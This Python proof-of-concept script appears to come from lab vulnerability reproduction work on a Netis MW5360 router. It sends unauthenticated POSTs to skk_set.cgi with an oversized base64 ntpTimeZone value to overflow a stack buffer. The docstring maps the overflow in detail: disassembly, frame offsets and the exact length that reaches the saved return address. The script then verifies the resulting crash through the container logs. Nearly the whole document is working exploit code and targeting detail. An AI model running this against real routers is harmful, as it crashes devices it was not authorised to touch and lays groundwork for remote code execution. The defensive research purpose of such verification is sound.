#!/usr/bin/env python3
"""VULN-mw5360-41 — Netis Systems MW5360 V1.0.1.7563 unauthenticated stack-buffer
overflow via the skk_set.cgi `time_set` / `ntpTimeZone` form value (type 16
Base64 branch of loop_setTbl).  CWE-121/CWE-787.

Reachability (netis.cgi.mips, MIPS32-LE, base 0x400000, symbols from .dynsym):

  POST /cgi-bin/skk_set.cgi
    -> skk_set 0x419790
    -> loop_set 0x4193b4, iterating CGI_SET_FUNC_MAP 0x43b2a0 (20-byte entries)
       entry name "time_set" @0x43b6c4:
         f1 (+4) = 0x4148f4 time_set  (CountryStrSet wrapper, returns 0)
         f2 (+8) = 0x41493c time_call
         f3 (+0xc) = 0x4409d0 ex_timeset
       f1 returns 0 -> loop_set calls setTblList(params, entry)   0x419594
    -> setTblList 0x41653c (reads `wl_idx`; absent -> skip wlan table)
    -> loop_setTbl(params, entry, mib_table /*0x43d5d8*/,
                   pMib /* *(u32*)0x43b8e0 */)                 0x416618

loop_setTbl 0x41552c (frame 0x1d8):
  0x415550..0x415564  memset($fp+0x40, 0, 0x100)   <-- 0x100-byte stack buffer
  0x4155a0            skk_get_http_value(params, entry, descriptor)
                      -> get_form_value(params, descriptor+4 /* inline name */)
  descriptor 0x44 bytes: name@+4, type@+0x2c, offset@+0x30, size@+0x38,
                         stride@+0x3a, sub@+0x3c
  `ntpTimeZone` descriptor (libapmib.so MIB table, record @ file 0x3a958):
    type = 16 (Base64 string), offset = 0x11f0, size = 8
  type 16 dispatches via jump table 0x427ac8[16] -> 0x416020:

    00416020  addiu $t8, $fp, 0x40
    00416024  move  $a0, $t8
    00416028  lw    $a1, 0x34($fp)        ; raw form value (base64 text)
    0041602c  jal   Base64decode          ; PLT 0x42a370 — NO length argument
    00416034..00416054  descriptor.offset @0x30 -> pMib + offset
    00416058  addiu $t8, $fp, 0x40
    0041605c  move  $a0, v0
    00416060  move  $a1, t8
    00416064  jal   strcpy               ; decoded string -> pMib + 0x11f0

Base64decode writes the decoded bytes plus a NUL into $fp+0x40 with no size
check.  The frame layout of loop_setTbl:

    $fp+0x40 .. $fp+0x13f   memset 0x100 buffer
    $fp+0x140 .. $fp+0x1cb  frame padding (no live locals)
    $fp+0x1cc               saved $s0
    $fp+0x1d0               saved $fp
    $fp+0x1d4               saved $ra         (0x194 bytes past the buffer)
    $fp+0x1d8 .. 0x1e4      saved a0..a3

So a base64 form value that decodes to N bytes writes N+1 bytes starting at
$fp+0x40: N >= 396 reaches saved $s0, N >= 400 saved $fp, N >= 404 saved $ra
(the NUL terminator lands on the next byte).

Measured thresholds (fresh containers, one decode length per container,
`ntpTimeZone=base64('A'*N)`), recorded here as the boundary evidence for the
stack write itself:

    N <= 396   HTTP 200 ["SUCCESS"]  no segv   (0x100 buffer is already
               overflowed from N=257 on, but only frame padding is touched;
               the 8-byte ntpTimeZone MIB field is overrun by 388 bytes too and
               the JSON still comes back)
    N = 397..399  ["SUCCESS"]  no segv
    N = 400    HTTP 200 empty body, qemu "uncaught target signal 11"
               (saved $fp low byte zeroed)  -> next skk_set ["LOCK"]
    N = 401/402  HTTP 200 empty body + boa.log segv_handler line
    N = 403    HTTP 200 empty body, qemu uncaught signal 11 (no segv line)
    N = 404    HTTP 200 empty body + "./skk_set.cgi(segv_handler+0x40)[0x4071d0]"
               (NUL lands on saved $ra; the previous 4 bytes already made
               saved $fp = 0x41414141)
    N = 420    same segv_handler line

This entry is NOT VULN-mw5360-23 (urlFilterList/comment): that one keeps the
decoded value <= 0x100 (the 0x100 buffer is not overrun) and is an out-of-bounds
strcpy into the 32-byte `comment` MIB field, crashing through heap corruption at
~175 decoded bytes.  Here the crash is caused by the Base64decode write itself
crossing the 0x100 stack buffer:
  * a decoded 404-byte value whose first byte is 0x00 (strcpy copies an empty
    string, no MIB write at all) still crashes with the same segv_handler line
    (measured on a separate fresh container);
  * MIB-field overrun alone (decoded 396 bytes into the 8-byte ntpTimeZone
    field, 388 bytes past it) does not crash.
Also not CVE-2026-152159 (loop_setTbl's IP branch, type 6 strcpy of the raw
form value into $fp+0x40).

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line;
  2. unauthenticated context: skk_get.cgi routerState reports login_flag=0
     (no Cookie is ever sent);
  3. control: ntpTimeZone=base64("UTC+8") (5 decoded bytes) -> ["SUCCESS"],
     no segv_handler line;
  4. control: ntpTimeZone=base64('A'*256) (decoded length == the 0x100 buffer:
     NUL at $fp+0x100; also 248 bytes past the 8-byte MIB field) -> ["SUCCESS"],
     no segv_handler line;
  5. control: ntpTimeZone=base64('A'*396) (decoded 396: 140 bytes past the
     0x100 buffer, stopping just short of saved $s0 at $fp+0x1cc; 388 bytes
     past the 8-byte MIB field) -> ["SUCCESS"], no segv_handler line;
  6. trigger: ntpTimeZone=base64('A'*404) (decoded 404: writes through
     $fp+0x194 -> saved $ra at $fp+0x1d4) does not return ["SUCCESS"]
     (HTTP 200, empty body: the CGI dies mid-request);
  7. trigger: boa.log gains "./skk_set.cgi(segv_handler+0x40)[0x4071d0]";
  8. post-crash state: the next skk_set.cgi request returns ["LOCK"];
  9. MIB visually confirms the strcpy target: skk_get.cgi routerState shows
     pingWdogEnable == "65" (0x41) and pingWdogIp == 'A'*73 — the 404 bytes
     written at pMib+0x11f0 (ntpTimeZone.offset) reach pingWdogIp at 0x133b
     (0x11f0..0x1383 = 404 bytes -> 0x133b..0x1383 = 73 bytes), i.e. the
     descriptor offset 0x11f0 is confirmed at runtime;
 10. boa itself is still alive: GET /login.html -> 200.

The 396-byte control (5) deliberately pre-writes 0x11f0..0x137b, so after the
trigger (6) the pingWdogIp length distinguishes the two: 65 before the trigger
(0x133b..0x137b) vs 73 after it (0x133b..0x1383).

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port (lab-only helper; on a real device the segfault is
the same).

Usage:
    python3 poc/vuln-mw5360-41-stkof-settbl-ntptimezone.py --target http://127.0.0.1:56222
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-41-stkof-settbl-ntptimezone.py --target 127.0.0.1 --port 56222
"""
import argparse
import base64
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_MARK = "skk_set.cgi(segv_handler"
CONTROL_VALUE = b"UTC+8"      # 5 decoded bytes, fits the 8-byte MIB field
BUF_FILL = 256                # 0x100: exactly the memset buffer, NUL at $fp+0x100
PAD_END = 396                 # last decoded length before saved $s0 ($fp+0x1cc)
TRIGGER_LEN = 404             # 0x194 past $fp+0x40 -> saved $ra at $fp+0x1d4
PING_WDOG_IP_AFTER = 73       # 0x133b..0x1383 with 404 bytes written at 0x11f0
PING_WDOG_ENABLE_AFTER = "65"  # 0x41 = 'A' at MIB 0x133a


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        # boa.log carries non-UTF-8 bytes (binary junk from the firmware's own
        # script errors) — decode with errors="replace" instead of text=True.
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def b64(data: bytes) -> str:
    return base64.b64encode(data).decode()


def time_set_post(base, ntp_timezone_value, timeout=15):
    """POST the time_set request (same field set the web UI sends)."""
    params = {
        "mode_name": "skk_set",
        "time_set": "1",
        "app": "sys_time",
        "wl_link": "0",
        "ntpEnabled": "1",
        "ntpTimeZone": ntp_timezone_value,
        "CountryStr": "RU",
        "ntpServIp": "1.1.1.1",
    }
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def json_field(body, key):
    m = re.search(r'"' + re.escape(key) + r'"\s*:\s*"([^"]*)"', body)
    return m.group(1) if m else None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline: no segv record yet -------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0,
               f"segv_count={n0}")

    # --- 2. unauthenticated context -----------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    lf = json_field(body, "login_flag") or "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3. control: 5 decoded bytes -> SUCCESS, no crash --------------------
    st, body = time_set_post(base, b64(CONTROL_VALUE))
    checks.add("control: ntpTimeZone=base64('UTC+8') -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control: 5-byte ntpTimeZone adds no segv_handler to boa.log",
               n1 == n0, f"segv_count {n0}->{n1}")

    # --- 4. control: decoded 256 fills the 0x100 buffer exactly -------------
    st, body = time_set_post(base, b64(b"A" * BUF_FILL))
    checks.add("control: ntpTimeZone=base64('A'*256) (decoded == 0x100 buffer, "
               "NUL at $fp+0x100) -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    checks.add("control: 256 decoded bytes adds no segv_handler to boa.log",
               n2 == n1, f"segv_count {n1}->{n2}")

    # --- 5. control: decoded 396 overruns the 0x100 buffer into frame padding
    #        and overruns the 8-byte MIB field by 388 bytes, still no crash ---
    st, body = time_set_post(base, b64(b"A" * PAD_END))
    checks.add("control: ntpTimeZone=base64('A'*396) (decoded 396: 140 bytes past "
               "the 0x100 buffer, stops before saved $s0) -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    log3 = boa_log(container)
    n3 = log3.count("segv_handler")
    checks.add("control: 396 decoded bytes adds no segv_handler to boa.log",
               n3 == n2, f"segv_count {n2}->{n3}")

    st, pre_state = http_request(f"{base}{STATE_QUERY}")
    pre_ping = json_field(pre_state, "pingWdogIp")
    checks.add("control: MIB overrun visible in skk_get (pingWdogIp == 'A'*65 "
               "after 396 decoded bytes at 0x11f0)",
               st == 200 and pre_ping == "A" * 65,
               f"HTTP {st} pingWdogIp_len={len(pre_ping) if pre_ping is not None else None}")

    # --- 6. trigger: decoded 404 reaches saved $ra at $fp+0x1d4 -------------
    st, body = time_set_post(base, b64(b"A" * TRIGGER_LEN))
    checks.add("trigger: ntpTimeZone=base64('A'*404) (decoded 404 -> saved $ra "
               "at $fp+0x1d4) does not return [\"SUCCESS\"] (CGI dies mid-request)",
               not (st == 200 and '"SUCCESS"' in body),
               f"HTTP {st} body={body[:80]!r}")

    # --- 7. trigger evidence: segv_handler line in boa.log -------------------
    log4 = boa_log(container)
    n4 = log4.count("segv_handler")
    tail = " | ".join(log4.strip().splitlines()[-2:])
    checks.add("trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV)",
               n4 > n3 and SEGV_MARK in log4,
               f"segv_count {n3}->{n4} tail={tail[:200]}")

    # --- 8. post-crash state: the dead CGI left the global lock behind -------
    st, body = time_set_post(base, b64(CONTROL_VALUE))
    checks.add("post-crash: next skk_set.cgi request returns [\"LOCK\"]",
               st == 200 and '"LOCK"' in body,
               f"HTTP {st} body={body[:80]!r}")

    # --- 9. MIB shows the strcpy target: 404 bytes at pMib+0x11f0 ------------
    st, post_state = http_request(f"{base}{STATE_QUERY}")
    post_ping = json_field(post_state, "pingWdogIp")
    post_enable = json_field(post_state, "pingWdogEnable")
    checks.add("post-crash: skk_get shows pingWdogEnable='65' and pingWdogIp='A'*73 "
               "(404-byte strcpy at pMib+0x11f0 reaches 0x133b..0x1383)",
               st == 200 and post_enable == PING_WDOG_ENABLE_AFTER
               and post_ping == "A" * PING_WDOG_IP_AFTER,
               f"HTTP {st} pingWdogEnable={post_enable} "
               f"pingWdogIp_len={len(post_ping) if post_ping is not None else None}")

    # --- 10. boa is still alive -----------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200,
               f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi time_set=1 ntpTimeZone="
          "base64('A'*404) overflowed loop_setTbl's 0x100 stack buffer "
          "($fp+0x40) in the type-16 Base64decode branch: decoded 404 bytes -> "
          "saved $ra at $fp+0x1d4 -> HTTP 200 empty body, boa.log gained "
          "'./skk_set.cgi(segv_handler+0x40)[0x4071d0]', next request -> "
          "[\"LOCK\"], skk_get showed pingWdogIp='A'*73; controls decoded "
          "5/256/396 bytes (incl. 140 bytes past the 0x100 buffer and 388 past "
          "the 8-byte MIB field) -> [\"SUCCESS\"], no segv; login_flag=0")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
